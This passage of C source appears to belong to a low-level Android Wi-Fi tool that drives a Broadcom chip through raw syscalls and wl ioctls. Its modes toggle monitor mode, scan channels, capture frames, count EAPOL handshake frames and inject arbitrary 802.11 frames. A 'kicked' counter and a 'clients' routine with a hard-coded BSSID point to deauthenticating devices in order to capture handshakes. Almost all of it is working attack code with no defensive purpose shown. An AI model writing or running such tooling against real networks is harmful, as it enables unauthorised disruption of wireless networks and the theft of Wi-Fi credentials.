            *(int *)(ph + 8) = (int)n; *(int *)(ph + 12) = (int)n;
            sc3(64, ofd, (long)ph, 16);
            sc3(64, ofd, (long)pkt, n);
            cnt++;
        }
        sc3(57, ofd, 0, 0);
        puts_("frames="); nums(cnt); puts_(" kicked="); nums(kicked); puts_("\n");
        int zero = 0;
        struct wl_ioctl off; off.cmd = 108; off.buf = &zero; off.len = 4; off.set = 1; off.used = 0; off.needed = 0; off.driver = 0;
        wl_call(s, ifr, &off);
        puts_("monitor off\n");
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "scanall")) {
        struct netent arr[64]; int n = 0;
        for (int ch = 1; ch <= 13; ch++) scan_pass(s, ch, arr, &n);
        puts_("nets="); nums(n); puts_("\n");
        for (int i = 0; i < n; i++) {
            const unsigned char *b = arr[i].bssid;
            const char *hx = "0123456789abcdef";
            for (int j = 0; j < 6; j++) { char h2[2]; h2[0]=hx[b[j]>>4]; h2[1]=hx[b[j]&15]; sc3(64,1,(long)h2,2); if (j<5) sc3(64,1,(long)":",1); }
            puts_("|"); puts_(arr[i].ssid); puts_("|ch="); nums(arr[i].ch); puts_("\n");
        }
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "setch")) {
        long ch = argc > 2 ? atoi_(argv[2]) : 11;
        char ifr[64]; mk_ifr(ifr, "wlan0");
        if_up(s, "wlan0", 1);
        int chv = (int)ch;
        struct wl_ioctl ci; ci.cmd = 30; ci.buf = &chv; ci.len = 4; ci.set = 1; ci.used = 0; ci.needed = 0; ci.driver = 0;
        puts_("chan="); nums(wl_call(s, ifr, &ci)); puts_("\n");
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "mononly")) {
        long spec = argc > 2 ? atoi_(argv[2]) : 0x100B;
        if_up(s, "wlan0", 1);
        char ifr[64]; mk_ifr(ifr, "wlan0");
        puts_("chanspec="); nums(set_chanspec(s, spec)); puts_("\n");
        int one = 1;
        struct wl_ioctl on; on.cmd = 108; on.buf = &one; on.len = 4; on.set = 1; on.used = 0; on.needed = 0; on.driver = 0;
        puts_("mon="); nums(wl_call(s, ifr, &on)); puts_("\n");
        long ts[2]; ts[0] = 1; ts[1] = 0; sc3(101, 0, (long)ts, 0);
        puts_("up="); nums(if_up(s, "radiotap0", 1)); puts_("\n");
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "eapol")) {
        const char *f = argc > 2 ? argv[2] : "/data/local/tmp/capauto.pcap";
        long n = count_eapol(f);
        puts_("eapol="); nums(n); puts_("\n");
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "hold")) {
        const char *b = argc > 2 ? argv[2] : "";
        const char *l = argc > 3 ? argv[3] : "";
        long secs = argc > 4 ? atoi_(argv[4]) : 20;
        const char *sf = argc > 5 ? argv[5] : "";
        long period = argc > 6 ? atoi_(argv[6]) : 1000;
        long ch = argc > 7 ? atoi_(argv[7]) : 11;
        hold_run(s, b, l, secs, sf, period, ch);
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "clients")) {
        const char *b = argc > 2 ? argv[2] : "88:9e:96:8a:c7:0e";
        long ch = argc > 3 ? atoi_(argv[3]) : 11;
        long secs = argc > 4 ? atoi_(argv[4]) : 20;
        const char *ss = argc > 5 ? argv[5] : "";
        clients_run(s, b, ch, secs, ss);
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "cap")) {
        const char *ifn = argc > 2 ? argv[2] : "radiotap0";
        long want = argc > 3 ? atoi_(argv[3]) : 10;
        cap_frames(ifn, want);
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "io")) {
        long cmd = argc > 2 ? atoi_(argv[2]) : 0x600;
        long setf = argc > 3 ? atoi_(argv[3]) : 0;
        long blen = argc > 4 ? atoi_(argv[4]) : 64;
        char ifr[64]; mk_ifr(ifr, "wlan0");
        char buf[512];
        for (int i = 0; i < 512; i++) buf[i] = 0;
        struct wl_ioctl io;
        io.cmd = (u32)cmd; io.buf = buf; io.len = (u32)blen; io.set = (u8)setf; io.used = 0; io.needed = 0; io.driver = 0;
        long r = wl_call(s, ifr, &io);
        puts_("ret="); nums(r); puts_(" used="); nums(io.used); puts_(" data=");
        for (int i = 0; i < 48; i++) {
            unsigned char b = (unsigned char)buf[i];
            if (b >= 32 && b < 127) { char c = (char)b; sc3(64, 1, (long)&c, 1); }
            else { const char *hx = "0123456789abcdef"; char h2[2]; h2[0] = hx[b >> 4]; h2[1] = hx[b & 15]; sc3(64, 1, (long)h2, 2); }
        }
        puts_("\n");
        sc3(93, r < 0 ? 1 : 0, 0, 0);
    }
    if (eq_(argv[1], "inject")) {
        /* inject <hex-кадр 802.11> — заголовок inject_frame: len, pad, type=0 (FW добавит radiotap) */
        const char *hex = argc > 2 ? argv[2] : "40000000ffffffffffff";
        char buf[512];
        long n = 0;
        while (hex[0] && hex[1] && n < 500) {
            int hi = hexval(hex[0]); int lo = hexval(hex[1]);
            if (hi < 0 || lo < 0) break;
            buf[4 + n] = (char)((hi << 4) | lo);
            n++; hex += 2;
        }
        long total = n + 4;
        *(u16 *)(buf + 0) = (u16)total;
        buf[2] = 0;
        buf[3] = 0;
        char ifr[64]; mk_ifr(ifr, "wlan0");
        struct wl_ioctl io;
        io.cmd = 408; io.buf = buf; io.len = (u32)total; io.set = 1; io.used = 0; io.needed = 0; io.driver = 0;
        long r = wl_call(s, ifr, &io);
        puts_("inject ret="); nums(r); puts_(" len="); nums(total); puts_("\n");
        sc3(93, r < 0 ? 1 : 0, 0, 0);
    }
    puts_("unknown mode\n");
    sc3(93, 1, 0, 0);
}
